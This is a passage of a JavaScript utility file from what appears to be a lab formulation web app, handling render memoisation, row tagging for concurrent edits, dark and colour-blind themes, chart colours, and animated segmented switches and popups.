  if (!n) return '';
  return `<span class="fl-more-wrap"><span class="fl-more-rest">${restHtml}</span><button type="button" class="fl-more-btn" data-n="${n}" onclick="event.stopPropagation();flMoreInlineToggle(this)" title="Show all">+${n} more</button></span>`;
}
function flMoreInlineToggle(btn) {
  const w = btn && btn.closest('.fl-more-wrap'); if (!w) return;
  const open = !w.classList.contains('is-open');
  w.classList.toggle('is-open', open);
  btn.textContent = open ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.text.assigned.c5a08e1667", { defaultValue: "show less" }) : ('show less')) : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.text.assigned.dd5bd2a232", { defaultValue: "+{{p0}} more", p0: btn.getAttribute('data-n') }) : (`+${btn.getAttribute('data-n')} more`));
}

// ---- Per-draw memo (build 11l) --------------------------------------------
// A view is drawn from many helpers that each scan whole collections: for every
// formula, "its samples" (all samples) and "their test reports" (all reports);
// for every batch, "its formula" and that formula's cost. Fine at 500 records;
// quadratic at 20,000. Profiled on a 20,000-record workspace (e2e
// profile-boot.mjs), a warm reload spent 10.4 of 14.7 s drawing the Dashboard,
// most of it re-deriving the same indexes and costs.
//
// While a draw runs (the router opens a pass around each render), these helpers
// build each index ONCE and reuse it; outside a pass they compute fresh, exactly
// as before. Any save clears the pass (saveDB → flPassInvalidate), so a draw
// never reads an index older than a write it made. Results keep the records'
// order in their collection, so nothing renders differently.
let _flPassDepth = 0, _flPassCache = null;
function flPassBegin() { if (_flPassDepth++ === 0) _flPassCache = new Map(); }
function flPassEnd() { if (--_flPassDepth <= 0) { _flPassDepth = 0; _flPassCache = null; } }
function flPassInvalidate() { if (_flPassCache) _flPassCache.clear(); }
// ---- Rows addressed by position (build 11v) --------------------------------
// The composition table, the batch as-prepared table and the sample variant
// rows save each cell edit to list[idx], idx baked in at render. A teammate
// adding, removing or reordering rows meanwhile (the page is not repainted
// while you type, 11u) shifted what idx pointed at, so an edit could land on
// the wrong ingredient, or a Remove delete the wrong one. Each row now carries
// a tag (data-row-tag): what it is (ingredient / sub-formula / name) and which
// occurrence of that, and handlers find the row by it. Gone: say so, redraw.
function flRowKey(row) {
  if (!row || typeof row !== 'object') return '?';
  if (row.id) return 'id:' + row.id;
  if (row.formulationId) return 'f:' + row.formulationId;
  if (row.ingredientId) return 'i:' + row.ingredientId;
  return 'n:' + String(row.name || row.ingredientName || '').trim().toLowerCase();
}
function flRowTag(list, i) {
  const k = flRowKey(list[i]);
  let n = 0;
  for (let j = 0; j < i; j++) if (flRowKey(list[j]) === k) n++;
  return k + '#' + n;
}
// ref: the element the edit came from (its row's data-row-tag), a tag string,
// or nothing (old callers: idx as given).
function flRowResolve(list, idx, ref) {
  if (!Array.isArray(list)) return -1;
  let tag = null;
  if (typeof ref === 'string') tag = ref;
  else if (ref && typeof ref.closest === 'function') { const t = ref.closest('[data-row-tag]'); tag = t ? t.getAttribute('data-row-tag') : null; }
  if (tag == null) return list[idx] != null ? idx : -1;
  if (list[idx] != null && flRowTag(list, idx) === tag) return idx;
  for (let j = 0; j < list.length; j++) if (flRowTag(list, j) === tag) return j;
  return -1;
}
// Resolve, or report a row that is no longer there and redraw.
function flRowAt(list, idx, ref, redraw) {
  const i = flRowResolve(list, idx, ref);
  if (i < 0 && Array.isArray(list)) {
    if (typeof toast === 'function') toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.16b197ab93", { defaultValue: "That row was changed on another device. The list is refreshed; try again." }) : ('That row was changed on another device. The list is refreshed; try again.')));
    try { if (typeof redraw === 'function') redraw(); } catch (_) {}
  }
  return i;
}
// A row's identity changed in place (a new ingredient picked): the tags of the
// rows still on screen follow, so the next edit in them still finds its row.
function flRowRetag(container, list, mutate) {
  const before = (list || []).map((_, j) => flRowTag(list, j));
  mutate();
  const map = {};
  before.forEach((t, j) => { map[t] = flRowTag(list, j); });
  if (container && container.querySelectorAll) container.querySelectorAll('[data-row-tag]').forEach(el => {
    const t = el.getAttribute('data-row-tag');
    if (map[t] != null) el.setAttribute('data-row-tag', map[t]);
  });
}

// During a draw, a lookup by id goes through the draw's index; outside one
// (an index would be rebuilt for every call) it stays a plain find (12a).
function flInPass() { return !!_flPassCache; }
function flFindById(dbKey, id) {
  if (_flPassCache) return flById(dbKey).get(id);
  return (db[dbKey] || []).find(x => x && x.id === id);   // eslint-disable-line no-undef
}

function flPassMemo(key, compute) {
  if (!_flPassCache) return compute();
  if (_flPassCache.has(key)) return _flPassCache.get(key);
  const v = compute();
  _flPassCache.set(key, v);
  return v;
}
// Records of db[dbKey] grouped by a field: Map(value → [records in db order]).
function flGroupBy(dbKey, field) {
  return flPassMemo('grp:' + dbKey + ':' + field, () => {
    const m = new Map();
    (db[dbKey] || []).forEach(r => {   // eslint-disable-line no-undef
      if (!r) return;
      const k = r[field];
      let a = m.get(k); if (!a) m.set(k, a = []);
      a.push(r);
    });
    return m;
  });
}
// Records of db[dbKey] by id.
function flById(dbKey) {
  return flPassMemo('id:' + dbKey, () => {
    const m = new Map();
    (db[dbKey] || []).forEach(r => { if (r && r.id != null && !m.has(r.id)) m.set(r.id, r); });   // eslint-disable-line no-undef
    return m;
  });
}
// The records of db[dbKey] whose `field` is one of `values` (a Set or array), in
// db order — the same result as db[dbKey].filter(r => values.has(r[field])).
function flWhereIn(dbKey, field, values) {
  if (!_flPassCache) {
    const s = values instanceof Set ? values : new Set(values);
    return (db[dbKey] || []).filter(r => r && s.has(r[field]));   // eslint-disable-line no-undef
  }
  const g = flGroupBy(dbKey, field), out = [];
  (values instanceof Set ? [...values] : values).forEach(v => { const a = g.get(v); if (a) out.push(...a); });
  if (out.length < 2) return out;
  const pos = flPassMemo('pos:' + dbKey, () => { const m = new Map(); (db[dbKey] || []).forEach((r, i) => m.set(r, i)); return m; });   // eslint-disable-line no-undef
  return out.sort((a, b) => pos.get(a) - pos.get(b));
}


// ---- Colour mode + colour-blind safe colours (Preferences → Appearance → Colors) ----
// One app-wide choice each (Jun, 2026-10-09). They replace the per-view switches: Test
// Reports / Stability / Test Compare had their own ☾ Dark (formlab_test_dark), DOE Analyze its
// own ☾ Dark and ⊙ CB-safe, and Compare a ⏿ CB-safe — two dark modes and two colour-blind
// palettes that did not agree.
//   Colour mode: 'light' (default) | 'dark' | 'system' (follows the OS), per device. index.html
//   stamps <html data-theme> before paint from the same key; flApplyColorMode() keeps it current
//   and fires 'fl-themechange' so views with their own dark styling (body.testing-dark,
//   body.asm-darkplots, charts) follow.
//   Colour-blind safe: the existing synced view preference formlab_viz_colorblind, now read by
//   every chart (the viz engine already did; DOE Analyze follows via 'fl-cbchange').
function flColorMode() {
  try { const v = localStorage.getItem('formlab_color_mode'); return (v === 'dark' || v === 'system') ? v : 'light'; }
  catch (_) { return 'light'; }
}
function _flSystemPrefersDark() {
  try { return !!(window.matchMedia && window.matchMedia('(prefers-color-scheme: dark)').matches); } catch (_) { return false; }
}
function flIsDarkTheme() {
  return typeof document !== 'undefined' && document.documentElement.getAttribute('data-theme') === 'dark';
}
// Dark color (27h): 'black' (default) or 'blue' (the navy dark mode had before), per device.
// Stamped as <html data-dark="blue">; the dark neutrals in styles.css (--dkn-*) read it.
function flDarkTint() {
  try { return localStorage.getItem('formlab_dark_tint') === 'blue' ? 'blue' : 'black'; } catch (_) { return 'black'; }
}
// A dark-mode color written from JS (canvas, SVG attributes), where a CSS variable can't reach:
// the old navy slate → its near-black twin, unless Dark color is Blue. Same table as styles.css --dkn-*.
const _FL_DK = { '#111827': '#13141a', '#334155': '#393b45', '#e2e8f0': '#e1e3e7', '#94a3b8': '#9d9fac', '#cbd5e1': '#cfd1d9',
  '#0f172a': '#0c0e13', '#f1f5f9': '#eef0f5', '#64748b': '#6c6e76', '#22324d': '#262a33', '#475569': '#494b55', '#1f2937': '#1c1e25',
  '#273244': '#292b33', '#2b3646': '#2a2c34', '#374151': '#373941', '#1b2433': '#1f2128', '#1e293b': '#1f2129', '#1a2234': '#1a1b1f',
  '#7b8aa0': '#828490', '#556070': '#686a71', '#18212f': '#181a1e', '#2f3b4d': '#2b2d31', '#151c28': '#15171b', '#1a2230': '#191b1f',
  '#0f141d': '#0f1115', '#0b1220': '#0e1014' };
function flDk(hex) {
  const k = String(hex || '').toLowerCase();
  return (_FL_DK[k] && flDarkTint() !== 'blue') ? _FL_DK[k] : hex;
}
function setDarkTint(t) {
  try { if (t === 'blue') localStorage.setItem('formlab_dark_tint', 'blue'); else localStorage.removeItem('formlab_dark_tint'); } catch (_) {}
  flApplyColorMode();
  try { window.dispatchEvent(new CustomEvent('fl-themechange', { detail: { dark: flIsDarkTheme() } })); } catch (_) {}
}
function flApplyColorMode() {
  if (typeof document === 'undefined') return;
  const mode = flColorMode();
  const dark = mode === 'dark' || (mode === 'system' && _flSystemPrefersDark());
  const root = document.documentElement;
  if (flDarkTint() === 'blue') root.setAttribute('data-dark', 'blue'); else root.removeAttribute('data-dark');
  const before = root.getAttribute('data-theme');
  root.setAttribute('data-theme', dark ? 'dark' : 'light');
  if (before !== root.getAttribute('data-theme')) {
    try { window.dispatchEvent(new CustomEvent('fl-themechange', { detail: { dark } })); } catch (_) {}
  }
}
function setColorMode(mode) {
  try { localStorage.setItem('formlab_color_mode', (mode === 'dark' || mode === 'system') ? mode : 'light'); } catch (_) {}
  flApplyColorMode();
}
// Boxes a fetch fills in (storage meter, backups, sessions…) were drawn "Loading…" on every re-render of their tab,
// then jumped when the answer came: Color in Preferences redrew the Reviews box (Jun, 15 Nov). flKeepFilled reads
// what they show before the re-render, flPutFilled puts it into the fresh markup, and the fetch swaps in its answer
// (usually the same). Only within one workspace: after a switch the boxes start from "Loading…" again.
let _flFilledWs = null;
function _flFillWsKey() {
  try { const u = window.__pro && window.__pro.getCurrentUser ? window.__pro.getCurrentUser() : null; return (u && (u.workspaceId || u.id)) || 'local'; } catch (_) { return 'local'; }
}
function flKeepFilled(ids) {
  const ws = _flFillWsKey(), same = _flFilledWs === null || _flFilledWs === ws, kept = {};
  _flFilledWs = ws;
  if (!same || typeof document === 'undefined') return kept;
  ids.forEach(id => { const el = document.getElementById(id); if (el && el.isConnected) kept[id] = el.innerHTML; });
  return kept;
}
function flPutFilled(kept) {
  if (!kept || typeof document === 'undefined') return;
  Object.keys(kept).forEach(id => { const el = document.getElementById(id); if (el) el.innerHTML = kept[id]; });
}
function flColorblindSafe() {
  try { return localStorage.getItem('formlab_viz_colorblind') === '1'; } catch (_) { return false; }
}
function setColorblindSafe(on) {
  if (typeof saveViewPref === 'function') saveViewPref('formlab_viz_colorblind', on ? '1' : '0');
  else { try { localStorage.setItem('formlab_viz_colorblind', on ? '1' : '0'); } catch (_) {} }
  if (typeof _applyVizColorblindFromStorage === 'function') _applyVizColorblindFromStorage();
  try { window.dispatchEvent(new CustomEvent('fl-cbchange', { detail: { on: !!on } })); } catch (_) {}
}
if (typeof window !== 'undefined' && window.matchMedia) {
  try {
    window.matchMedia('(prefers-color-scheme: dark)').addEventListener('change', () => { if (flColorMode() === 'system') flApplyColorMode(); });
  } catch (_) {}
}

// ---- Chart ink: canvas colours that follow the theme (dark mode stage 3) ----
// Charts draw on canvas, where CSS variables don't reach, so their colours come from here.
// flInk(lightColour) returns that exact colour in Light and its dark counterpart in Dark:
// every chart keeps its current look in Light (same rule as the --dk tokens in stage 2).
const _FL_INK_DARK = {
  '#0f172a': '#f1f5f9', '#1e293b': '#e2e8f0', '#334155': '#cbd5e1', '#475569': '#94a3b8',
  '#64748b': '#94a3b8', '#94a3b8': '#7b8aa0', '#cbd5e1': '#475569', '#e2e8f0': '#2f3b4d',
  '#f1f5f9': '#2b3646', '#f8fafc': '#18212f', '#fff': '#1f2937', '#ffffff': '#1f2937',
};
function flInk(light) {
  if (!flIsDarkTheme()) return light;
  return _FL_INK_DARK[String(light).toLowerCase()] || light;
}
// Diverging heatmap cells in Dark. The light ramps run through white, so a mid value was a
// bright tile on the dark card and the pale low end read as "nothing". In Dark they run
// low color → slate (the card's raised tone) → high color; t is −1…1, and strength is how
// far |t| = 1 goes toward the end color. Light never calls this.
const _FL_DIVERGE_MID = [43, 54, 70];
function flDarkDiverge(t, lowRgb, highRgb, strength = 1) {
  const a = Math.max(0, Math.min(1, Math.abs(t))) * strength;
  const end = t < 0 ? lowRgb : highRgb;
  const c = [0, 1, 2].map(k => Math.round(_FL_DIVERGE_MID[k] + (end[k] - _FL_DIVERGE_MID[k]) * a));
  return `rgb(${c[0]},${c[1]},${c[2]})`;
}
// Chart.js's own defaults (axis text, grid lines, legend) for every chart that sets none — in
// Dark only. Light keeps Chart.js's originals, recorded the first time, so no chart changes there.
let _flChartDefaults0 = null;
function flApplyChartDefaults() {
  if (typeof Chart === 'undefined' || !Chart.defaults) return;
  if (!_flChartDefaults0) _flChartDefaults0 = { color: Chart.defaults.color, borderColor: Chart.defaults.borderColor };
  if (flIsDarkTheme()) { Chart.defaults.color = '#94a3b8'; Chart.defaults.borderColor = '#2f3b4d'; }
  else { Chart.defaults.color = _flChartDefaults0.color; Chart.defaults.borderColor = _flChartDefaults0.borderColor; }
}
if (typeof window !== 'undefined') {
  window.addEventListener('fl-themechange', () => {
    flApplyChartDefaults();
    // Charts bake their colours in when drawn: redraw the open page.
    if (typeof _flRedrawView === 'function') { try { _flRedrawView(); } catch (_) {} }
  });
  flApplyChartDefaults();                         // Chart.js loads in <head>, before this file
  window.addEventListener('load', flApplyChartDefaults);
}

// Quill keeps its link box inside the page by default, so near the left edge of the text it slid under the sidebar.
// Bounds: the dialog the editor is in, else the main content area.
function flQuillBounds(mount) {
  return (mount && mount.closest && mount.closest('.modal, #content')) || document.body;
}

// The rich-text toolbars are icons with no words: each button says what it does on hover.
const FL_QUILL_TIPS = { bold: 'Bold', italic: 'Italic', underline: 'Underline', strike: 'Strikethrough', blockquote: 'Quote', 'code-block': 'Code block', link: 'Add link', clean: 'Clear formatting' };
function flQuillTips(quill) {
  const tb = quill && quill.getModule && quill.getModule('toolbar');
  const box = tb && tb.container;
  if (!box) return;
  box.querySelectorAll('button').forEach(b => {
    const cls = Array.from(b.classList).find(c => c.indexOf('ql-') === 0);
    const k = cls ? cls.slice(3) : '';
    const tip = k === 'list' ? (b.value === 'ordered' ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.d90ec986c9", { defaultValue: "Numbered list" }) : ('Numbered list')) : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.7589253ba0", { defaultValue: "Bulleted list" }) : ('Bulleted list'))) : FL_QUILL_TIPS[k];
    if (tip) { b.setAttribute('data-tip', tip); b.setAttribute('aria-label', tip); }
  });
  const style = box.querySelector('.ql-picker.ql-header .ql-picker-label');
  if (style) style.setAttribute('data-tip', 'Text style');
}

// Write markup only when it changed: rewriting identical markup restarts whatever animates inside it (the drawn check
// on Resolved and Approved replayed on every background re-read). Compares what was written, as innerHTML reads back
// differently from the string that set it.
function flSetHtml(el, html) {
  if (!el || el._flWritten === html) return false;
  el._flWritten = html;
  el.innerHTML = html;
  return true;
}

// A list's filter row opens and closes with a short slide (Jun, 20 Nov: "like discuss and AI drawer"), now that it is
// capped at part of the screen. Closing waits for the slide, then hides the row; a second click mid-slide wins.
// Reduced motion, or a row outside a list card (no cap to slide to): the old instant show / hide.
// The filter row's own ✕ (12-17): Batches, Samples, Test Reports and Projects keep their chips in a row of the list,
// which had no way to put it away but the Filter button again; the other lists' filter panel has one. Top right,
// staying there while the chips scroll.
function flFilterRowCloseHtml(onclick) {
  return `<div class="fl-filter-row-x"><button type="button" class="ing-filter-overlay-close" onclick="${onclick}" aria-label="Close filters"><span class="fl-cross" aria-hidden="true"></span></button></div>`;
}
function flFilterRowShow(row, show) {
  if (!row) return;
  clearTimeout(row._flSlideT);
  row.classList.remove('is-opening', 'is-closing');
  const still = typeof matchMedia === 'function' && matchMedia('(prefers-reduced-motion: reduce)').matches;
  const slides = !still && row.parentElement && row.parentElement.classList.contains('list-card');
  if (show) {
    row.style.display = '';
    if (slides) { void row.offsetWidth; row.classList.add('is-opening'); row._flSlideT = setTimeout(() => row.classList.remove('is-opening'), 240); }
    return;
  }
  if (!slides || row.style.display === 'none') { row.style.display = 'none'; return; }
  row.classList.add('is-closing');
  row._flSlideT = setTimeout(() => { row.style.display = 'none'; row.classList.remove('is-closing'); }, 200);
}

// ── Sliding switches (27h) ───────────────────────────────────────────────────
// Every segmented control (.view-toggle Table/Cards/Group, .asm-toggle-group, .fl-seg-group) gets a
// pill that slides from the old choice to the new one, and can be dragged: press and it glides to the
// pointer and grows a little, drag and it follows, release and it snaps to the nearest option, which is
// then clicked. While dragging, only the part of a label under the pill takes the selected color.
// The views re-render these on every click, so a group is known by a key (its nearest id'd ancestor,
// its index there and its labels) and its last pill spot is kept under that key. The Analyze overlay's
// toggles keep their own glider (.has-glider) and are left alone.
const FL_SEG_SEL = '.view-toggle, .asm-toggle-group, .fl-seg-group';
const _flSegLast = new Map();
let _flSegRaf = 0, _flSegDragging = false;
// The switch you just pressed: only its fresh copy slides from the old spot. A page change redraws other
// switches with the same labels (Table / Cards / Group on every list), and those must just appear in place.
let _flSegIntent = null;
function _flSegKey(g) {
  const host = g.parentElement && g.parentElement.closest('[id]');
  const peers = host ? [...host.querySelectorAll(FL_SEG_SEL)] : [];
  const labels = [...g.children].filter(b => b.tagName === 'BUTTON').map(b => b.textContent.trim()).join('|');
  return (host ? host.id : '') + '#' + peers.indexOf(g) + ':' + labels;
}
function _flSegButtons(g) { return [...g.children].filter(b => b.tagName === 'BUTTON' && b.offsetWidth); }
function _flSegEligible(g) {
  return g.isConnected && !g.classList.contains('has-glider') && !g.closest('#asm-analyze-overlay') && g.offsetWidth > 0;
}
// The selected look, clipped to the pill: copies of the buttons drawn in the selected color (and marked
// .fl-seg-hl-btn so a switch can give its icons and subtitles their selected look too), shown only where the pill is.
// The real buttons all take the plain look meanwhile (.fl-seg-dragging), so text, icons and color move WITH the pill
// instead of jumping when the click lands (Dan, 13 Dec).
function _flSegHlLayer(g, spots, onColor) {
  const hl = document.createElement('div'); hl.className = 'fl-seg-hl'; hl.setAttribute('aria-hidden', 'true');
  for (const sp of spots) {
    const c = sp.b.cloneNode(true); c.removeAttribute('id'); c.removeAttribute('onclick'); c.tabIndex = -1; c.classList.remove('on'); c.classList.add('fl-seg-hl-btn');
    c.querySelectorAll('[id]').forEach(n => n.removeAttribute('id'));
    c.style.cssText += `;position:absolute;left:${sp.x}px;top:${sp.y}px;width:${sp.w}px;height:${sp.h}px;margin:0;color:${onColor}!important;background:transparent!important;box-shadow:none!important`;
    hl.appendChild(c);
  }
  g.appendChild(hl);
  return hl;
}
function _flSegClip(g, x, w, gr, r) {
  return `inset(0 ${Math.max(0, g.clientWidth - x - w - (gr || 0))}px 0 ${Math.max(0, x - (gr || 0))}px round ${r || '9px'})`;
}
// A fresh switch sliding from the old spot: the selected look and the pill's color travel with it.
function _flSegSlideLook(g, pill, on, from, to) {
  const spots = _flSegButtons(g).map(b => ({ b, x: b.offsetLeft, y: b.offsetTop, w: b.offsetWidth, h: b.offsetHeight }));
  if (spots.length < 2 || spots.some(sp => sp.y !== spots[0].y) || (typeof matchMedia === 'function' && matchMedia('(prefers-reduced-motion: reduce)').matches)) return;
  const hl = _flSegHlLayer(g, spots, getComputedStyle(on).color);
  g.classList.add('fl-seg-dragging', 'fl-seg-sliding');
  hl.style.clipPath = _flSegClip(g, from.x, from.w, 0, to.r);
  void hl.offsetWidth;
  hl.classList.add('fl-seg-slide');
  hl.style.clipPath = _flSegClip(g, to.x, to.w, 0, to.r);
  setTimeout(() => { hl.remove(); g.classList.remove('fl-seg-dragging', 'fl-seg-sliding'); }, 220);
}
function _flSegSync() {
  _flSegRaf = 0;
  if (_flSegDragging || typeof document === 'undefined') return;
  for (const g of document.querySelectorAll(FL_SEG_SEL)) {
    if (!_flSegEligible(g)) continue;
    const btns = _flSegButtons(g), ons = btns.filter(b => b.classList.contains('on')), on = ons.length === 1 ? ons[0] : null;
    let pill = g.querySelector(':scope > .fl-seg-pill');
    // Nothing chosen, or several (a multi-select row): the plain fills.
    if (!on || btns.length < 2) { if (pill) pill.remove(); g.classList.remove('fl-seg-has-pill'); continue; }
    if (!pill) { pill = document.createElement('span'); pill.className = 'fl-seg-pill'; pill.setAttribute('aria-hidden', 'true'); g.prepend(pill); }
    // The group must be the pill's positioning box BEFORE anything is measured: offsetLeft is taken from the
    // offsetParent, and until .fl-seg-has-pill (position: relative) is on, that was some far ancestor, so a
    // freshly drawn switch put its pill hundreds of px away and slid it back a frame later (Dan, 5 Dec, 29e).
    g.classList.add('fl-seg-has-pill');
    const to = { x: on.offsetLeft, y: on.offsetTop, w: on.offsetWidth, h: on.offsetHeight, r: getComputedStyle(on).borderTopLeftRadius };
    const key = _flSegKey(g), from = _flSegLast.get(key);
    to.bg = getComputedStyle(pill).backgroundColor;
    _flSegLast.set(key, to);
    const place = p => { pill.style.width = p.w + 'px'; pill.style.height = p.h + 'px'; pill.style.borderRadius = p.r; pill.style.transform = `translate(${p.x}px, ${p.y}px)`; };
    const at = pill._at;
    const same = at && at.x === to.x && at.y === to.y && at.w === to.w && at.h === to.h;
    if (!same) {
      const meant = _flSegIntent && _flSegIntent.key === key && Date.now() - _flSegIntent.t < 1500;
      if (!at && meant && from && (from.x !== to.x || from.y !== to.y || from.w !== to.w) && from.h === to.h) {   // a fresh group after a switch: slide from the old spot
        // The pill starts in the old choice's color (a switch may color each choice) and eases to the new one.
        const recolor = from.bg && from.bg !== to.bg;
        pill.style.transition = 'none'; place(from); if (recolor) pill.style.backgroundColor = from.bg;
        void pill.offsetWidth; pill.style.transition = ''; place(to); if (recolor) pill.style.backgroundColor = '';
        _flSegSlideLook(g, pill, on, from, to);
      } else if (!at) { pill.style.transition = 'none'; place(to); void pill.offsetWidth; pill.style.transition = ''; }
      else place(to);
      pill._at = to;
    }
    g.classList.add('fl-seg-has-pill');
  }
}
function flSegSchedule() { if (!_flSegRaf && typeof requestAnimationFrame === 'function') _flSegRaf = requestAnimationFrame(_flSegSync); }
if (typeof document !== 'undefined' && typeof MutationObserver !== 'undefined') {
  const _flSegStart = () => {
    new MutationObserver(flSegSchedule).observe(document.body, { childList: true, subtree: true, attributes: true, attributeFilter: ['class', 'style', 'hidden'] });
    window.addEventListener('resize', () => { _flSegLast.clear(); document.querySelectorAll('.fl-seg-pill').forEach(p => { p._at = null; }); flSegSchedule(); });
    flSegSchedule();
  };
  if (document.body) _flSegStart(); else document.addEventListener('DOMContentLoaded', _flSegStart);
  // Drag. A trusted click after the release is dropped, so an option never runs twice.
  let eat = false;
  document.addEventListener('click', e => { if (eat && e.isTrusted) { eat = false; e.stopPropagation(); e.preventDefault(); } }, true);
  // Keyboard or click on a switch counts as pressing it too (Enter/Space on a focused option).
  document.addEventListener('click', e => { const b = e.target.closest && e.target.closest('button'); const g = b && b.parentElement; if (g && g.matches && g.matches(FL_SEG_SEL)) _flSegIntent = { key: _flSegKey(g), t: Date.now() }; }, true);
  document.addEventListener('pointerdown', e => {
    if (e.button !== 0) return;
    const btn = e.target.closest && e.target.closest('button');
    const g = btn && btn.parentElement;
    if (!g || !g.matches || !g.matches(FL_SEG_SEL) || !g.classList.contains('fl-seg-has-pill') || btn.disabled) return;
    _flSegIntent = { key: _flSegKey(g), t: Date.now() };
    const pill = g.querySelector(':scope > .fl-seg-pill');
    const spots = _flSegButtons(g).map(b => ({ b, x: b.offsetLeft, y: b.offsetTop, w: b.offsetWidth, h: b.offsetHeight, c: b.offsetLeft + b.offsetWidth / 2 }));
    if (!pill || spots.length < 2 || spots.some(s => s.y !== spots[0].y)) return;   // a wrapped row: slide only, no drag
    _flSegDragging = true;
    const on = spots.find(s => s.b.classList.contains('on'));
    const onColor = on ? getComputedStyle(on.b).color : '#fff';
    g.querySelectorAll(':scope > .fl-seg-hl').forEach(n => n.remove());   // a slide still finishing
    g.classList.remove('fl-seg-sliding');
    const hl = _flSegHlLayer(g, spots, onColor);
    g.classList.add('fl-seg-dragging');
    // Where the pill is along the row, 0 at the first option and 1 at the last: a switch that colors each option
    // blends its pill between them as it is dragged (--fl-seg-t).
    const span = spots[spots.length - 1].c - spots[0].c || 1;
    const along = cx => g.style.setProperty('--fl-seg-t', Math.min(1, Math.max(0, (cx - spots[0].c) / span)).toFixed(3));
    const gx = () => g.getBoundingClientRect().left + g.clientLeft;
    const lo = spots[0].x, hi = spots[spots.length - 1].x + spots[spots.length - 1].w, y = spots[0].y, h = spots[0].h;
    const at = cx => {
      cx = Math.min(spots[spots.length - 1].c, Math.max(spots[0].c, cx));
      let i = 0; while (i < spots.length - 2 && cx > spots[i + 1].c) i++;
      const a = spots[i], b = spots[i + 1], t = (cx - a.c) / (b.c - a.c || 1), w = a.w + (b.w - a.w) * t;
      return { x: cx - w / 2, w, cx };
    };
    const place = (x, w, grow) => {
      const gr = grow ? w * 0.025 : 0; x = Math.min(hi - w - gr, Math.max(lo + gr, x));
      pill.style.width = w + 'px';
      pill.style.transform = `translate(${x}px, ${y}px)${grow ? ' scale(1.05, 1.1)' : ''}`;
      hl.style.clipPath = _flSegClip(g, x, w, gr, pill.style.borderRadius);
      along(x + w / 2);
    };
    { const r = pill.getBoundingClientRect(), x = r.left - gx(); hl.style.clipPath = `inset(0 ${Math.max(0, g.clientWidth - x - r.width)}px 0 ${Math.max(0, x)}px round 9px)`; }
    void hl.offsetWidth;
    pill.classList.add('fl-seg-ease'); hl.classList.add('fl-seg-ease');
    const easeT = setTimeout(() => { pill.classList.remove('fl-seg-ease'); hl.classList.remove('fl-seg-ease'); pill.style.transition = 'background-color .2s, box-shadow .2s'; }, 130);
    let cur = at(e.clientX - gx());
    place(cur.x, cur.w, true);
    try { g.setPointerCapture(e.pointerId); } catch (_) {}
    const move = ev => { cur = at(ev.clientX - gx()); place(cur.x, cur.w, true); };
    const up = ev => {
      g.removeEventListener('pointermove', move); g.removeEventListener('pointerup', up); g.removeEventListener('pointercancel', up);
      try { g.releasePointerCapture(e.pointerId); } catch (_) {}
      clearTimeout(easeT); pill.classList.remove('fl-seg-ease'); hl.classList.remove('fl-seg-ease');
      const cancelled = ev.type === 'pointercancel';
      let pick = spots.reduce((best, sp) => Math.abs(sp.c - cur.cx) < Math.abs(best.c - cur.cx) ? sp : best, spots[0]);
      if (cancelled && on) pick = on;
      pill.style.transition = ''; pill.classList.add('fl-seg-snap'); hl.classList.add('fl-seg-snap');
      place(pick.x, pick.w, false);
      const done = () => { hl.remove(); g.classList.remove('fl-seg-dragging'); g.style.removeProperty('--fl-seg-t'); pill.classList.remove('fl-seg-snap'); _flSegDragging = false; };
      if (cancelled || pick.b.classList.contains('on')) { setTimeout(() => { done(); pill._at = null; flSegSchedule(); }, 170); if (!cancelled) { eat = true; setTimeout(() => { eat = false; }, 0); } return; }
      eat = true; setTimeout(() => { eat = false; }, 0);
      // The view re-renders the group: its fresh pill starts where this one ended.
      _flSegLast.set(_flSegKey(g), { x: pick.x, y, w: pick.w, h, r: pill.style.borderRadius, bg: getComputedStyle(pill).backgroundColor });
      setTimeout(() => { done(); pick.b.click(); }, 150);
    };
    g.addEventListener('pointermove', move); g.addEventListener('pointerup', up); g.addEventListener('pointercancel', up);
  });
}

// ── Dropdown hover corners (27h) ─────────────────────────────────────────────
// Every popup has 14px corners now; a row's hover fill matches them: its radius is 14px less its inset
// from the popup's edge (4px at least), so the fill's corners run parallel to the popup's. Menus differ
// in padding (0 to 16px), so this is measured on the row being hovered rather than set per menu.
const FL_POP_SEL = '.fl-menu, .card-kebab-menu, .ing-card-kebab-menu, .fl-dd-menu, .dash-add-menu, .dash-preset-menu, .sort-panel, .fl-combo-panel, .pro-ws-dropdown, .formula-popover, .sample-popover, .amt-conv-popover, .ta-multi-panel, .ta-menu, .ta-totals-menu, .pro-float-pop, .sidebar-account-popup, .topbar-of-menu, .attach-menu, .ws-menu, .proj-staff-menu, .fl-cell-pop, .fl-tool-pop, .fl-qc-pop, .fr-gbar-pop, .fr-msel-menu, .fl-unit-combo-pop, .fl-sv-menu, .fl-ppick-menu, .fl-chip-pop, .view-info-popover, .pro-viewonly-pop';
// ── One dismiss rule for every popup (Dec 2026) ─────────────────────────────────
// While a popup is open, a press outside it only closes it: the press never reaches
// the button, row or link underneath (Dan: "any buttons take priority over the
// Views close"). One press, one job, like a desktop menu. The kebab menus did this
// with their own backdrop; this makes it the rule for all of them.
// Left alone: hover cards (they close on their own), and a press in a text field,
// so a combo's own input still takes the caret.
// Only popups that a press OPENS and that close again. FL_POP_SEL (below) is a styling
// list and also names things that are always on screen (the sketcher's tool buttons,
// Find Results' chart bars) or open on hover (a cut-off cell's full text): counting
// those as "open" would swallow every click on the page.
const FL_POP_OPEN = '.fl-menu.open, .card-kebab-menu.open, .ing-card-kebab-menu, .fl-dd-menu, .dash-add-menu, .dash-preset-menu, ' +
  '.sort-panel, .fl-combo-panel, .pro-ws-dropdown, .amt-conv-popover, .ta-multi-panel, .ta-menu, .ta-totals-menu, .pro-float-pop, ' +
  '.sidebar-account-popup, .topbar-of-menu.open, .attach-menu, .ws-menu, .proj-staff-menu, .fr-msel-menu, .fl-unit-combo-pop, ' +
  '.fl-sv-menu, .fl-ppick-menu, .view-info-popover, .pro-viewonly-pop, .fld-menu, #col-picker, .fl-qc-pop, .fl-foryou-pop';   // quick calc + For you joined Dec 2026
function _flOpenPops() {
  if (typeof document === 'undefined') return [];
  return [...document.querySelectorAll(FL_POP_OPEN)].filter(p => {
    // A popup playing its close animation is already closed: a press then (often the
    // same button, to open it again) must go through, not be used up closing it twice.
